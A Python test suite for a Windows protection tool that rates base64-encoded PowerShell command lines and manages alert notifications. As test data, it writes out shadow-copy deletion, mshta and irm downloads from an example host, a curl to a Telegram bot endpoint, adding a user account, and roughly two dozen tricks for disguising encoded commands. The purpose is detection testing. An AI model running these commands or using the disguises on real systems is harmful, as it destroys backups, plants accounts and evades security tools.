# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Encoded PowerShell commands: Ellis reads what they say, applies all its rules to that, and tells about one it cannot judge
once. Who signed the program that started it changes nothing. Nothing here is run; the command lines are only rated as text,
and their addresses are documentation addresses."""
import base64
import gzip
import json
import os
import threading
import unittest
from unittest import mock

from tests import _env                              # noqa: F401  (first: the scratch data folder)
import elevate as V
import engine as E
import protect as P
import seal
import singularity as SG
import syscheck as S

PS = os.path.join(os.environ.get('SystemRoot', r'C:\Windows'), 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe')
TOOL = {'pid': 4000, 'name': 'tool.exe', 'path': r'C:\Users\me\AppData\Local\tool\tool.exe', 'signer': 'Example Tools, Inc.'}
# like the helper of a coding assistant: it reads a command as data and describes it, and never runs it
HELPER = ('trap{exit 1};$env:PSModulePath=$PSHOME+"/Modules";$ErrorActionPreference="SilentlyContinue"\n'
          '$text = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String([Console]::In.ReadToEnd()))\n'
          '$ast = [System.Management.Automation.Language.Parser]::ParseInput($text, [ref]$null, [ref]$null)\n'
          'foreach ($n in $ast.FindAll({ param($x) $x -is [System.Management.Automation.Language.InvokeMemberExpressionAst] }, $true)) {\n'
          '    $list += @{ type = $n.GetType().Name; text = $n.Extent.Text } }\n') + '# what each part is called\n' * 30


HARM = 'vss' + 'admin delete ' + 'shadows /all'
WEB = 'ms' + 'hta ht' + 'tps://files.example.com/a'
CODED = PS + ' -NoProfile -EncodedCommand '
UNREADABLE = base64.b64encode(bytes(range(256)) * 8).decode()
BLOCK = "$x = '" + 'QUJD' * 500 + "'"


def b64(text, tail=b''):
    return base64.b64encode(text.encode('utf-16-le') + tail).decode()


def enc(text, opts='-NoProfile -NonInteractive'):
    return f'{PS} {opts} -EncodedCommand ' + b64(text)


def rated(cmd):
    r = E.new_result('process')
    E.analyze_command(r, cmd)
    E.finalize(r)
    return r


def check(cmd, tool='powershell.exe', **who):
    p = {'pid': 4242, 'ppid': 4000, 'name': tool, 'cmd': cmd, 'path': PS}
    who = None if who.get('path') == '' else dict(TOOL, **who)
    with mock.patch.object(S, 'launcher', return_value=(who, 'tool.exe -> powershell.exe')), \
            mock.patch.object(V, 'own_child', return_value=False):
        out = [f for f in S.check_process(p, {4242: p}) if 'command' in f['title']]
    return out[0] if out else None


def level(cmd, **who):
    return (check(cmd, **who) or {}).get('level')


def kind(cmd, **who):
    return check(cmd, **who)['kind']


def spaced(s, n, gap=' '):
    return '"' + gap.join(s[i:i + n] for i in range(0, len(s), n)) + '"'


class Read(unittest.TestCase):
    def test_harm_is_seen_however_it_is_wrapped(self):
        whole = len(b64(HELPER)) // 8 * 8
        for how, cmd in {
            'short': CODED + b64(HARM),
            'an odd byte at the end': CODED + b64(HARM + ' #', b'A'),
            'a soft hyphen': CODED + b64(HARM + ' #\u00ad'),
            'half a letter pair': CODED + b64(HARM + ' #', b'\x00\xd8'),
            'a zero letter': CODED + b64(HARM + ' #\0'),
            'blanks in the value': CODED + spaced(b64(HARM + ' #' + 'x' * 40), 32),
            'tabs in the value': CODED + spaced(b64(HARM + ' #' + 'x' * 900), 32, '\t'),
            'quotes in the switch': PS + ' -NoProfile -e""nc ' + b64(HARM),
            'quotes in the value': CODED + b64(HARM)[:16] + '""' + b64(HARM)[16:],
            'after a long harmless start and a blank': CODED + '"' + b64(HELPER).rstrip('=')[:whole] + ' ' + b64(';' + HARM) + '"',
            'inside cmd /c': r'C:\Windows\System32\cmd.exe /c "powershell -enc ' + b64(HARM) + '"',
            'encoded in encoded': CODED + b64('powershell -enc ' + b64(HARM)),
            'the second of two': CODED + b64('$n = 1; $n + 1; $n') + ' -enc ' + b64(HARM),
            'in the wrapper of Ellis': CODED + V.encoded_command(HARM),
            'a line break in the value': CODED + b64(HELPER).rstrip('=')[:whole] + '\r\n' + b64(';' + HARM),
            'after an escaped quote': PS + ' -x \\" -enc "' + b64(HELPER).rstrip('=')[:whole] + ' ' + b64(';' + HARM) + '"',
            'two dashes': PS + ' --enc ' + b64(HARM),
            'a blank in the switch': PS + ' "-enc " ' + b64(HARM),
            'more after it, in cmd': 'cmd /c powershell -enc ' + b64(HARM) + '&exit',
            'thrown away output': 'cmd /c powershell -enc ' + b64(HARM) + '>nul',
            'a caret in the switch': 'cmd /c powershell -e^nc ' + b64(HARM),
            'in a script, before a semicolon': CODED + b64('powershell -enc ' + b64(HARM) + ';exit'),
            'in a script, in single quotes with a blank': CODED + b64("powershell -enc '" + b64(HARM)[:40] + ' ' + b64(HARM)[40:] + "'"),
            'in a script, after a lone quote': CODED + b64('# 5" disk\npowershell -enc "' + b64(HARM)[:40] + ' ' + b64(HARM)[40:] + '"'),
            'in a script, in brackets': CODED + b64('$x = (powershell -enc ' + b64(HARM) + ')'),
            'in a script, as a list': CODED + b64("Start-Process powershell -ArgumentList '-enc','" + b64(HARM) + "'"),
        }.items():
            with self.subTest(how):
                f = check(cmd)
                self.assertEqual((f['level'], f['kind']), ('high', ''))
                self.assertIn('suspicious command', f['title'])

    def test_a_rule_that_is_only_about_command_lines(self):
        plain, coded = rated(PS + ' -Command ' + WEB), rated(CODED + b64(WEB))
        self.assertLessEqual({x[1] for x in plain['reasons'] if x[0] > 0}, {x[1] for x in coded['reasons']})
        self.assertGreaterEqual(coded['score'], plain['score'])
        self.assertEqual(level(CODED + b64(WEB)), 'high')

    def test_the_program_that_started_it_changes_nothing(self):
        for text, want in ((HELPER, 'medium'), (HELPER + 'Remove-Item $HOME\\Documents\\old -Recurse -Force', 'medium'),
                           (HELPER + 'Remove-Item $HOME\\Documents -Recurse -Force', 'high'), (HARM, 'high')):
            for who in ({}, {'signer': ''}, {'signer': 'Microsoft Windows'}, {'name': 'winword.exe', 'path': r'C:\x\winword.exe'},
                        {'name': 'ellis-engine.exe', 'path': r'C:\Program Files\Ellis\ellis-engine.exe'}, {'path': ''}):
                self.assertEqual(level(enc(text), **who), want, (text[:20], who))

    def test_says_what_it_found(self):
        f = check(enc(HELPER))
        self.assertIn('tool.exe started powershell.exe with an encoded command', f['title'])
        self.assertIn('no sign of harm', f['title'])
        self.assertIn('What it says', f['detail'])
        self.assertIn('ParseInput', f['detail'], 'the text can be read, not only its code')
        self.assertIn('could not read all of it', check(CODED + UNREADABLE)['title'])
        self.assertIn('Something to look at', check(enc(HELPER + '& ([scriptblock]::Create($text))'))['title'])
        self.assertIsNone(check(CODED + b64('$n = 1; Write-Output $n')), 'a short one with nothing in it is not reported')

    def test_hidden(self):
        for opts in ('-WindowStyle Hidden', '-NoP -win hidden'):
            self.assertEqual(level(enc(HELPER, opts)), 'medium', 'Ellis read all of it')
            for cmd in (f'{PS} {opts} -enc {UNREADABLE}', enc(HELPER + BLOCK, opts)):
                f = check(cmd)
                self.assertEqual((f['level'], f['kind']), ('high', ''), 'hidden twice over: told every time')

    def test_hidden_wherever_the_switch_is(self):
        big = base64.b64encode(bytes(range(256)) * 70).decode()
        for cmd in (f'{PS} -w hidden -enc "{UNREADABLE[:20]} {UNREADABLE[20:]}"', f'{PS} -enc {big} -w hidden',
                    f'{PS} -w hidden -WorkingDirectory C:\\{"a" * 210} -enc {UNREADABLE}',
                    f'"{PS}" "-NoProfile" "-WindowStyle" "Hidden" "-EncodedCommand" "{UNREADABLE}"', f'{PS} "-w" hidden -enc {UNREADABLE}',
                    f'{PS} -w{" " * 25}" hidden" -enc {UNREADABLE}'):
            f = check(cmd)
            self.assertEqual((f['level'], f['kind']), ('high', ''), cmd[80:140])
        self.assertEqual(level(enc(HELPER) + ' -w hidden'), 'medium')

    def test_hidden_with_a_sign_of_harm_stays_high(self):
        for sign in ('[Reflection.Assembly]::' + 'Load($b)', 'Register-Scheduled' + 'Task -TaskName x -Action $a'):
            f = check(enc(HELPER + sign, '-w hidden'))
            self.assertEqual((f['level'], f['kind']), ('high', ''), sign[:12])
        self.assertTrue(check(enc(HELPER + '[Reflection.Assembly]::' + 'Load($b)'))['harm'], 'told for what it does, also with a window')

    def test_what_could_not_be_read_is_not_called_read(self):
        stage = 'QUJD' * 3000
        other = base64.b64decode(V.encoded_command('XX')).decode('utf-16-le')
        packed = base64.b64encode(gzip.compress(HARM.encode()) + b'more').decode()
        inner = enc(HARM)
        for _ in range(3):
            inner = 'powershell -enc ' + b64(inner)
        for how, cmd in {
            'a block beside it': f'cmd /c "set X={stage}&& {enc(HELPER, "-w hidden")}"',
            'a block as its arguments': enc(HELPER, '-w hidden -encodedarguments ' + stage),
            'a block cut in pieces': enc(HELPER + '$x = ' + '+'.join(["'" + 'QUJD' * 100 + "'"] * 8), '-w hidden'),
            'short data that it decodes': enc(HELPER + "$s = [Convert]::FromBase64" + "String('" + 'QUJD' * 10 + "'); & $s", '-w hidden'),
            'the same from a variable': enc(HELPER + "$b = '" + 'QUJD' * 10 + "'; [Convert]::FromBase64" + 'String($b)', '-w hidden'),
            'a value put together later': enc(HELPER + "$e = 'QUJD'; powershell -enc $e", '-w hidden'),
            'numbers on many lines': enc(HELPER + ('$x += ' + ','.join(['0x90'] * 40) + '\n') * 20, '-w hidden'),
            'a block behind a quote that cmd does not count': 'cmd /c ' + enc(HELPER, '-w hidden') + '^" & set Q=' + stage,
            'a list of numbers': enc(HELPER + '[Byte[]]$x = ' + ','.join(['0x4d'] * 900), '-w hidden'),
            'packed another way': enc(other.replace(other.split("'")[1], packed) + ' ' * 600, '-w hidden'),
            'too long to unpack': f'{PS} -w hidden -enc ' + V.encoded_command(' ' * (1 << 20) + HARM),
            'four layers deep': PS + ' -w hidden ' + inner[11:],
        }.items():
            with self.subTest(how):
                f = check(cmd)
                # (undisguise.py unpacks this one, and finds what it does)
                self.assertEqual((f['level'], f['kind']), ('critical' if how == 'packed another way' else 'high', ''))
        f = check(CODED + V.encoded_command('$n = 1\n' * 20000))
        self.assertIn('could not read all of it', f['title'])

    def test_a_command_that_is_not_encoded_is_told_for_what_it_does(self):
        task = 'Register-Scheduled' + 'Task -TaskName x -Action $a'
        for cmd in (f'{PS} -w hidden -c "{task}"', f'{PS} -w hidden -c "robocopy C:\\a D:\\b /e /copyall ; {task}"',
                    f'{PS} -c "$x = [Convert]::FromBase64' + f"String('{'QUJD' * 500}'); .\\a.ps1 $x\""):
            f = check(cmd)
            self.assertEqual((f['level'], f['harm'], bool(f['kind'])), ('medium', True, True), cmd[60:100])      # (once a day)
            self.assertIn('was started with a command that', f['title'])
            self.assertNotIn('What it says', f['detail'])

    def test_a_launcher_the_user_trusts(self):
        self.addCleanup(S.set_trusted_launchers, '')
        S.set_trusted_launchers(TOOL['signer'])
        self.assertEqual(level(enc(HELPER + '& ([scriptblock]::Create($text))')), 'info')
        self.assertEqual(level(CODED + UNREADABLE), 'medium')
        self.assertEqual(level(enc(HELPER + BLOCK)), 'medium')
        self.assertEqual(level(enc(HARM)), 'high')
        small = b64('$n = 1; $m = $n + 1; Write-Output $m')
        self.assertEqual(level(f'cmd /c {PS} -enc {small} & {PS} -c "{BLOCK}; .\\a.ps1 $x"', tool='cmd.exe'), 'medium', 'a block beside it')
        self.assertEqual(level(enc(HELPER + '[Reflection.Assembly]::' + 'Load($b)', '-w hidden')), 'high')

    def test_a_crafted_line_takes_no_time(self):
        import time
        nest = V.encoded_command('\n'.join('powershell -enc ' + V.encoded_command('$a=1; -e [char]65 \n' * 3000 + str(i)) for i in range(40)))
        many = [V.encoded_command('\n'.join('-e ' + b64(f'{i:09d}{k}') for i in range(1100))) for k in 'ab']
        for cmd in ('-enc ' + V.encoded_command('\n'.join('powershell -enc ' + x for x in many)), '-enc ' + V.encoded_command('$a=1; -e [char]65 \n' * 50000), '-enc ' + nest, '\\' * 32000, "-enc '" * 5000,
                    '-enc ' + b64('1,' * 5900), '"C:\\' * 6000, '-enc ' * 6000, '"' * 32000, '-enc "' + 'A ' * 16000, ('-enc ' + b64('-enc ' * 3) + ' ') * 500, "-e'" * 10000,
                    enc(('x' * 40 + ' ') * 300), '"' + '\\"' * 10000):
            t = time.perf_counter()
            check('powershell ' + cmd)
            self.assertLess(time.perf_counter() - t, 1.5, cmd[:20])

    def test_start_up_entries(self):
        coded = CODED + b64(HARM)
        entries = {'1': ('Service', 'svc', coded), '2': ('Run (user)', 'run', coded), '3': ('Scheduled task', '\\x', coded)}
        with mock.patch.object(S, 'autostart_entries', lambda *a, **k: entries):
            out = [f for f in S.audit_persistence() if 'command' in f['title']]
        self.assertEqual([f['level'] for f in out], ['high'] * 3)
        for f in out:
            self.assertIn('restore points', f['detail'], f['title'])

    def test_run_box(self):
        far = 'i' + 'rm ht' + 'tps://files.example.com/a -OutFile a.txt'
        self.assertEqual(S.runbox_risk('powershell -enc ' + b64(far))[0], 'critical')

    def test_an_office_program_that_starts_one(self):
        p = {'pid': 5, 'ppid': 6, 'name': 'powershell.exe', 'cmd': PS + ' -Command dir', 'path': PS}
        f = S.check_process(p, {6: {'pid': 6, 'name': 'winword.exe', 'path': '', 'ppid': 0}, 5: p})[0]
        self.assertEqual((f['level'], f['what']), ('high', p['cmd']), 'another command within two minutes is another finding')


class OwnWrapper(unittest.TestCase):
    def test_unpacks_only_its_own_wrapper(self):
        text = base64.b64decode(V.encoded_command('Get-Date # \u00e9')).decode('utf-16-le')
        self.assertEqual(V.unpacked(text), 'Get-Date # \u00e9')
        for bad in ('', text + ' ', text.replace('exit', 'Exit'), text.replace('$a=@();', '$a=@();$b=1;')):
            self.assertEqual(V.unpacked(bad), '')
        long = V.unpacked(base64.b64decode(V.encoded_command('#' * (2 << 20))).decode('utf-16-le'))
        self.assertEqual((len(long), long[-1]), ((1 << 16) + 1, '\ufffd'), 'only the start, and marked as such')

    def test_the_same_script_is_the_same_kind_on_every_start(self):
        kinds = set()
        for when in (1_800_000_000, 1_800_000_777):                     # the wrapper holds the time it was made
            with mock.patch('time.time', return_value=when):
                kinds.add(kind(CODED + V.encoded_command('Get-Date | Out-String\n' * 90)))
        self.assertEqual(len(kinds), 1)
        self.assertNotEqual(kinds, {kind(CODED + V.encoded_command('Get-Date | Out-Host\n' * 90))})


class Kind(unittest.TestCase):
    def test_any_other_text_is_another_kind(self):
        for x, y in (('$a = "203.0.113.5"', '$a = "198.51.100.77"'), ('[char]72+[char]105', '[char]66+[char]121'),
                     ('Set-X -Value 0', 'Set-X -Value 1'), ('abc', 'ABC'), ('a b', 'a  b')):
            self.assertNotEqual(kind(enc(HELPER + x)), kind(enc(HELPER + y)), x)
        self.assertNotEqual(kind(CODED + UNREADABLE), kind(CODED + base64.b64encode(bytes(range(255, -1, -1)) * 8).decode()))

    def test_the_program_that_started_it_counts_but_not_its_version(self):
        old, new, other = (rf'C:\Users\me\AppData\Local\{x}' for x in (
            r'tool\app-4.35.126\tool.exe', r'tool\app-4.36.1\tool.exe', r'pool\app-4.36.1\tool.exe'))
        self.assertEqual(kind(enc(HELPER), path=old), kind(enc(HELPER), path=new))
        self.assertNotEqual(kind(enc(HELPER), path=old), kind(enc(HELPER), path=other))

    def test_a_shell_in_between_is_not_a_second_one(self):
        for cmd in ('cmd.exe /c ' + enc(HELPER), r'"C:\Windows\system32\cmd.exe" /d /s /c "' + enc(HELPER) + '"',
                    'cmd /c ' + enc(HELPER).replace(PS, 'powershell'), enc(HELPER).replace(PS, f'"{PS}"')):
            self.assertEqual(kind(cmd, tool='cmd.exe'), kind(enc(HELPER)), cmd[:50])

    def test_another_command_beside_it_is_another_kind(self):
        one = 'cmd /c ' + enc(HELPER)
        kinds = {kind(c, tool='cmd.exe') for c in (one, one + r' & start C:\x\other.exe', one + r' & start C:\x\third.exe',
                                                  r'cmd /c rd /s /q C:\x & ' + enc(HELPER), one + ' -Extra 1')}
        self.assertEqual(len(kinds), 5)
        self.assertNotEqual(*(kind(one + '^" & start C:\\x\\' + x, tool='cmd.exe') for x in ('other.exe', 'third.exe')))

    def test_a_program_whose_path_is_not_known(self):
        self.assertNotEqual(kind(enc(HELPER), path=None, name='svchost.exe'), kind(enc(HELPER), path=None, name='services.exe'))


class Times:
    """Notifications in made-up time."""

    def setUp(self):
        self.now, self.popups, self.shown, self.kept, self.busy, self.works = 1000.0, [], [], [], False, True
        self.m = m = P.Monitor.__new__(P.Monitor)
        m.settings, m.dedup, m.emit = {'notify': True}, SG.Dedup(lambda: self.now), lambda e: self.shown.append(e['level'])
        for name, f in (('log_event', lambda *a: None), ('history_add', lambda *a: self.kept.append(a)), ('toast', self.toast),
                        ('quiet_now', lambda: self.busy)):
            p = mock.patch.object(P, name, f)
            p.start()
            self.addCleanup(p.stop)
        p = mock.patch.object(seal, 'ENABLED', True)
        p.start()
        self.addCleanup(p.stop)
        self.wipe()
        self.addCleanup(self.wipe)

    def wipe(self):
        P._told.clear()
        for f in (P._told_path(), P._told_path() + '.seal'):
            if os.path.exists(f):
                os.remove(f)

    def toast(self, title, text, urgent=False):
        if not self.works or self.busy and not urgent:
            return False
        self.popups.append((title, text))
        return True

    def start(self, cmd, **who):
        f = check(cmd, **who)
        self.m.say(f['level'], f['title'], f['detail'], f['path'], what=f['what'], kind=f['kind'])
        self.m.tell_waiting()

    def later(self, seconds):
        end = self.now + seconds
        while self.now < end:
            self.now += max(2.0, seconds / 200)
            self.m.tell_waiting()

    def restart(self):
        self.m.listed = self.m.waiting = None
        self.m.dedup = SG.Dedup(lambda: self.now)
        P._told.clear()


class Told(Times, unittest.TestCase):
    def test_one_helper_all_day_long(self):
        for _ in range(60):
            self.start(enc(HELPER))
            self.later(600)
        self.assertEqual((len(self.popups), len(self.shown), len(self.kept)), (1, 1, 1))
        self.restart()
        self.start(enc(HELPER))
        self.assertEqual((len(self.popups), len(self.shown)), (1, 2), 'after a restart: in the Event log, no notification')
        self.start(enc(HELPER + '# another'))
        self.later(100)
        self.assertEqual(len(self.popups), 2, 'another command is told')
        self.start(enc(HELPER), path=r'C:\Users\me\other\tool.exe')
        self.later(100)
        self.assertEqual(len(self.popups), 3, 'and the same one of another program')

    def test_many_different_ones_are_summed_up_and_none_is_lost(self):
        for i in range(40):
            self.start(enc(HELPER + f'# {i}'))
            if i == 20:
                self.start(enc(HELPER + '# new'), path=r'C:\y\new.exe')
            self.later(120)
        self.assertEqual(len(self.shown), 41, 'each is listed at once')
        self.assertEqual(len(self.popups), 4, 'three, and the one of the other program, which did not have to wait')
        self.later(5 * 3600)
        self.assertEqual(len(self.popups), 5)
        self.assertIn('37 different commands', self.popups[-1][1])
        self.later(3 * 86400)
        self.assertEqual(len(self.popups), 5)

    def test_high_is_never_dropped(self):
        for i in range(8):
            self.start(enc(HARM + f' /x{i}'))
        self.assertEqual(len(self.popups), 5)
        self.later(200)
        self.assertEqual(len(self.popups), 6)
        self.assertIn('HIGH', self.popups[-1][0])
        self.assertIn('3 different commands', self.popups[-1][1])

    def test_unknown_ones_do_not_use_up_the_places_of_a_bad_one(self):
        for i in range(9):
            self.start(enc(HELPER + f'# {i}'))
        self.start(enc(HARM), path=r'C:\y\new.exe')
        self.assertIn('HIGH', self.popups[-1][0])

    def test_hidden_is_told_once_a_day(self):
        for day in ('2026-12-24', '2026-12-25', '2026-12-26'):
            with mock.patch.object(S.time, 'strftime', lambda *a: day):
                for _ in range(4):
                    self.start(enc(HELPER, '-w hidden'))
                    self.later(600)
            self.later(86400)
        self.assertEqual(len(self.popups), 3)

    def test_hidden_and_unreadable_every_time(self):
        for _ in range(4):
            self.start(f'{PS} -w hidden -enc {UNREADABLE}')
            self.later(600)
        self.assertEqual([t for t, _ in self.popups], ['Ellis: HIGH risk'] * 4)

    def test_waits_for_a_full_screen_app_and_for_a_notification_that_failed(self):
        self.busy = True
        self.start(enc(HELPER))
        self.later(3600)
        self.assertEqual(self.popups, [])
        self.busy, self.works = False, False
        self.later(100)
        self.assertFalse(P.was_told(kind(enc(HELPER))), 'nobody saw it')
        self.works = True
        self.later(100)
        self.assertEqual(len(self.popups), 1)

    def test_notifications_switched_off(self):
        self.m.settings['notify'] = False
        self.start(enc(HELPER))
        self.later(100)
        self.assertEqual((len(self.popups), len(self.shown), len(self.kept)), (0, 1, 1))

    def test_switched_on_again(self):
        self.m.settings['notify'] = False
        self.start(enc(HELPER))
        self.later(600)
        self.m.settings['notify'] = True
        for _ in range(20):
            self.start(enc(HELPER))
            self.later(600)
        self.assertEqual((len(self.popups), len(self.shown)), (1, 1), 'told at the next start, once')

    def test_what_waits_outlives_the_monitor(self):
        made = [P.Monitor({'notify': True}, print) for _ in range(2)]
        self.assertIs(made[0].waiting, made[1].waiting)
        self.assertIs(made[0].waiting, P.WAITING)

    def test_a_notification_that_fails_is_not_tried_all_the_time(self):
        self.works, tries = False, []
        with mock.patch.object(P, 'toast', lambda *a, **k: tries.append(1) and False):
            self.start(enc(HELPER))
            for _ in range(300):
                self.now += 2
                self.m.tell_waiting()
        self.assertLessEqual(len(tries), 11)

    def test_a_program_in_a_new_folder_each_time_has_one_limit(self):
        for i in range(12):
            self.start(enc(HELPER + f'# {i}'), path=rf'C:\Users\me\AppData\Local\Temp\_MEI{9000 + i}\x.exe')
            self.later(300)
        self.assertEqual(len(self.popups), 3)

    def test_what_comes_in_while_a_notification_is_made_is_not_lost(self):
        w = SG.Waiting(lambda: self.now)
        w.add('a', 'one', 'medium', 't')
        who, items = w.due()
        w.add('a', 'two', 'medium', 't')
        w.done(who, items)
        self.now += 100
        self.assertEqual(w.due(), (['a'], {'two': ('medium', 't')}))

    def test_many_threads(self):
        w, stop, told, bad = SG.Waiting(), threading.Event(), set(), []
        w.GAP = w.LATER = 0

        def tell():
            try:
                while not stop.is_set() or w.groups:
                    who, items = w.due()
                    if items:
                        w.done(who, items)
                        told.update(items)
            except Exception as e:
                bad.append(e)
        t = threading.Thread(target=tell)
        t.start()
        makers = [threading.Thread(target=lambda n=n: [w.add(f'p{i % 7}', (n, i), 'medium', 't') for i in range(2000)]) for n in range(4)]
        [x.start() for x in makers]
        [x.join() for x in makers]
        stop.set()
        t.join(30)
        self.assertEqual((bad, len(told)), ([], 8000))


class Memory(Times, unittest.TestCase):
    """The list of what was told can make Ellis say something twice, never keep it quiet."""
    NEW = 'f' * 32

    def put(self, data, sealed):
        path = P._told_path()
        with open(path, 'wb') as f:
            f.write(data)
        if sealed is None:
            if os.path.exists(path + '.seal'):
                os.remove(path + '.seal')
        else:
            with open(path + '.seal', 'wb') as f:
                f.write(sealed)
        P._told.clear()

    def test_only_what_ellis_wrote_is_believed(self):
        self.start(enc(HELPER))
        path, k = P._told_path(), kind(enc(HELPER))
        with open(path, 'rb') as f, open(path + '.seal', 'rb') as g:
            good, mark = f.read(), g.read()
        self.assertEqual(list(json.loads(good)), [k], 'a fingerprint, not the command')
        planted = json.dumps({**json.loads(good), self.NEW: '2026-12-24'}).encode()
        for data, sealed in ((planted, mark), (planted, None), (b'\0\1', mark), (b'', mark), (b'[1]', None), (b'[' * 9000, None)):
            self.put(data, sealed)
            self.assertFalse(P.was_told(self.NEW), data[:20])
            self.assertFalse(P.was_told(k), data[:20])
        self.put(good, mark)
        self.assertTrue(P.was_told(k))

    def test_a_file_that_is_busy_is_neither_forgotten_nor_replaced(self):
        P.told_add(['a' * 32, 'b' * 32])
        for name, broken in (('read_own', mock.Mock(side_effect=PermissionError())), ('check', lambda *a: seal.BUSY)):
            P._told.clear()
            with mock.patch.object(seal, name, broken):
                self.assertFalse(P.was_told('a' * 32))
                P.told_add([self.NEW])
            self.assertTrue(P.was_told('a' * 32), name)
            self.assertTrue(P.was_told(self.NEW), name)
        P.told_add(['c' * 32])
        P._told.clear()
        self.assertEqual(set(P._told_list()), {'a' * 32, 'b' * 32, 'c' * 32, self.NEW})

    def test_a_disk_that_cannot_be_written(self):
        with mock.patch.object(P, '_write_synced', side_effect=OSError(28, 'full')):
            for _ in range(5):
                self.start(enc(HELPER))
                self.later(600)
        self.assertEqual(len(self.popups), 1, 'remembered until Ellis is closed')

    def test_bounded_and_what_is_in_use_stays(self):
        P.told_add(['a' * 32])
        with P._told_lock:
            P._told['list']['a' * 32] = '2026-01-01'
        P.told_add([f'{i:032x}' for i in range(P.TOLD_MAX - 1)])
        self.assertTrue(P.was_told('a' * 32), 'seen today, so it is the newest again')
        P.told_add([self.NEW])
        P._told.clear()
        self.assertEqual(len(P._told_list()), P.TOLD_MAX)
        self.assertTrue(P.was_told('a' * 32))
        self.assertFalse(P.was_told(f'{0:032x}'))


class Wiring(Times, unittest.TestCase):
    """The parts between the rating and what the user sees."""
    CHAT = 'curl ht' + 'tps://api.tele' + 'gram.org/bot123456:ABCDEFGHIJKLMNOPQRSTUVWXYZ012345678/sendMessage'

    def test_toast_says_whether_it_was_started(self):
        with mock.patch.object(P, 'quiet_now', return_value=False), mock.patch.object(P.subprocess, 'Popen') as start, \
                mock.patch.object(V, 'OWN_CHILDREN', set()):
            self.assertIs(TOAST('t', 'x'), True)
            start.side_effect = OSError()
            self.assertIs(TOAST('t', 'x'), False)
        with mock.patch.object(P, 'quiet_now', return_value=True), mock.patch.dict(P.TOAST, held=[]):
            self.assertIs(TOAST('t', 'x'), False)

    def test_the_monitor_passes_the_kind_on(self):
        self.m.commands = P.CommandWatch(lambda: True, threading.Event())
        for i in range(3):
            self.m.commands.notes.append(({'pid': 90001 + i, 'ppid': 4, 'name': 'powershell.exe', 'path': PS, 'cmd': enc(HELPER),
                                           'born': 1}, {}))
            self.m.judge_commands({})
            self.later(600)
        self.assertEqual(len(self.popups), 1)
        self.m.judged, self.m.chains, self.m.checked_exes = frozenset(), mock.Mock(), {}
        with mock.patch.object(S, 'proc_path_cmd', lambda pid, want_cmd=True: (PS, enc(HELPER))), \
                mock.patch.object(S, 'list_processes', lambda **k: {}):
            self.m.judge_started({'pid': 90009, 'ppid': 4, 'name': 'powershell.exe', 'path': PS, 'cmd': ''}, {})
        self.later(600)
        self.assertEqual(len(self.popups), 1)

    def test_the_loop_tells_what_waits(self):
        def nothing(*a, **k):
            return None
        m = P.Monitor(dict(self.m.settings, tripwire=False), nothing)
        self.addCleanup(m.stop_ev.set)
        with mock.patch.multiple(m, create=True, snapshot_files=dict, keep_scanning=nothing, keep_watching_commands=nothing,
                                 run_check=lambda x: True, stop_watchers=nothing, look_for_new_rules=nothing, say=nothing), \
                mock.patch.object(P, 'background_thread', nothing), mock.patch.object(P.GK, 'Gate', mock.Mock()), \
                mock.patch.object(P, 'removable_drives', list), mock.patch.object(m.stop_ev, 'wait', side_effect=[False, True]), \
                mock.patch.object(m, 'tell_waiting') as told, \
                mock.patch.multiple(P.S, list_processes=lambda **k: {}, autostart_entries=dict, reg_values=lambda *a: {}, tcp_table=list):
            m.run()
        self.assertEqual(told.call_count, 1)

    def test_a_sign_that_is_never_lowered(self):
        for sign in (self.CHAT, 'net us' + 'er helper secret /add'):
            f = check(enc(sign + ' #' + 'x' * 600))
            self.assertTrue(f['harm'], sign[:10])
            self.assertNotIn('an encoded command', f['title'])


TOAST = P.toast


if __name__ == '__main__':
    unittest.main()
